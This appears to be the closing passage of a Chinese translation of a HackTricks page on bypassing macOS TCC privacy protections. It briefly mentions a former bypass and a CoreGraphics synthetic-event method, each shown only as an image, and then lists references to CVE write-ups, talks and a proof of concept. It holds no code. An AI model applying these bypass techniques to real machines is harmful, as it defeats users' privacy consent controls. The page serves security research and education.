这种方法现在已不起作用，不过[**过去确实有效**](https://twitter.com/noarfromspace/status/639125916233416704/photo/1)**：**

<figure><img src="../../../../../images/image (29).png" alt=""><figcaption></figcaption></figure>

另一种使用[**CoreGraphics 事件**](https://objectivebythesea.org/v2/talks/OBTS_v2_Wardle.pdf)的方法：<sup>[[17]](#references)</sup>

<figure><img src="../../../../../images/image (30).png" alt="" width="563"><figcaption></figcaption></figure>



## <span class="translation-source-anchor" id="references"></span>参考资料

- [1] [CVE-2020–9934：绕过 macOS 透明度、同意与控制（TCC）框架](https://medium.com/@mattshockl/cve-2020-9934-bypassing-the-os-x-transparency-consent-and-control-tcc-framework-for-4e14806f1de8)
- [2] [意外与蓄意绕过 macOS TCC 用户隐私保护](https://www.sentinelone.com/labs/bypassing-macos-tcc-user-privacy-protections-by-accident-and-design/)
- [3] [CVE-2022-22655 - TCC 定位服务绕过（原始报告）](https://theevilbit.github.io/posts/cve-2022-22655/)
- [4] [卡门·圣迭戈究竟身在何处：滥用 macOS 定位服务](https://slyd0g.medium.com/where-in-the-world-is-carmen-sandiego-abusing-location-services-on-macos-10e9f4eefb71)
- [5] [Jamf 威胁实验室 - CVE-2024-44131：TCC 绕过可窃取 iCloud 数据](https://www.jamf.com/blog/tcc-bypass-steals-data-from-icloud/)
- [6] [SQLite - `test_sqllog.c`（SQLITE_ENABLE_SQLLOG 环境变量）](https://github.com/sqlite/sqlite/blob/master/src/test_sqllog.c)
- [7] [Apple - 允许 DYLD 环境变量授权](https://developer.apple.com/documentation/bundleresources/entitlements/com.apple.security.cs.allow-dyld-environment-variables)
- [8] [The Eclectic Light Company - 公证：强化运行时](https://eclecticlight.co/2021/01/07/notarization-the-hardened-runtime/)
- [9] [在 XCSSET 恶意软件中发现零日 TCC 绕过漏洞](https://www.jamf.com/blog/zero-day-tcc-bypass-discovered-in-xcsset-malware/)
- [10] [OBTS v5.0：《你的 Mac 上发生的事，会留在 Apple 的 iCloud 上吗？!》- Wojciech Regula](https://www.youtube.com/watch?v=_6e2LhmxVc0)
- [11] [macOS 新漏洞“powerdir”可能导致未经授权访问用户数据](https://www.microsoft.com/en-us/security/blog/2022/01/10/new-macos-vulnerability-powerdir-could-lead-to-unauthorized-user-data-access/)
- [12] [更改主目录并绕过 TCC，即 CVE-2020-27937](https://wojciechregula.blog/post/change-home-directory-and-bypass-tcc-aka-cve-2020-27937/)
- [13] [播放音乐并绕过 TCC（又称 CVE-2020-29621）](https://wojciechregula.blog/post/play-the-music-and-bypass-tcc-aka-cve-2020-29621/)
- [14] [如何劫持一只（火）狐](https://wojciechregula.blog/post/how-to-rob-a-firefox/)
- [15] [CVE-2023-26818——在 macOS 中利用 Telegram 绕过 TCC](https://danrevah.github.io/2023/05/15/CVE-2023-26818-Bypass-TCC-with-Telegram/)
- [16] [Kandji——揭示 Apple 漏洞：diskarbitrationd 和 storagekitd 审计（第二部分）](https://www.kandji.io/blog/macos-audit-story-part2)
- [17] [Patrick Wardle——Objective by the Sea v2.0：合成点击与 CoreGraphics 事件拦截](https://objectivebythesea.org/v2/talks/OBTS_v2_Wardle.pdf)
- [18] [breakpointHQ/TCC-ClickJacking——概念验证](https://github.com/breakpointHQ/TCC-ClickJacking)
- [19] [Stack Overflow——在 OS X 上设置环境变量](https://stackoverflow.com/questions/135688/setting-environment-variables-on-os-x/3756686#3756686)
- [20] [theevilbit——CVE-2020-9771：利用 mount_apfs 绕过 TCC 并提升权限](https://theevilbit.github.io/posts/cve_2020_9771/)
- [21] [theevilbit——CVE-2021-30808：通过覆盖挂载 TCC 数据库绕过 TCC](https://theevilbit.github.io/posts/cve-2021-30808/)
- [22] [绕过 macOS 隐私机制的 20 多种方法](https://www.youtube.com/watch?v=W9GxnP8c8FU)
- [23] [对 TCC 的完胜——绕过 macOS 隐私机制的 20 多种新方法](https://www.youtube.com/watch?v=a9hsxPdRxsY)
- [24] [从 Spotlight 到 Apple Intelligence——滥用一个零日漏洞，窃取驱动 macOS AI 的数据](https://objective-see.org/blog/blog_0x81.html)
{{#include ../../../../../banners/hacktricks-training.md}}
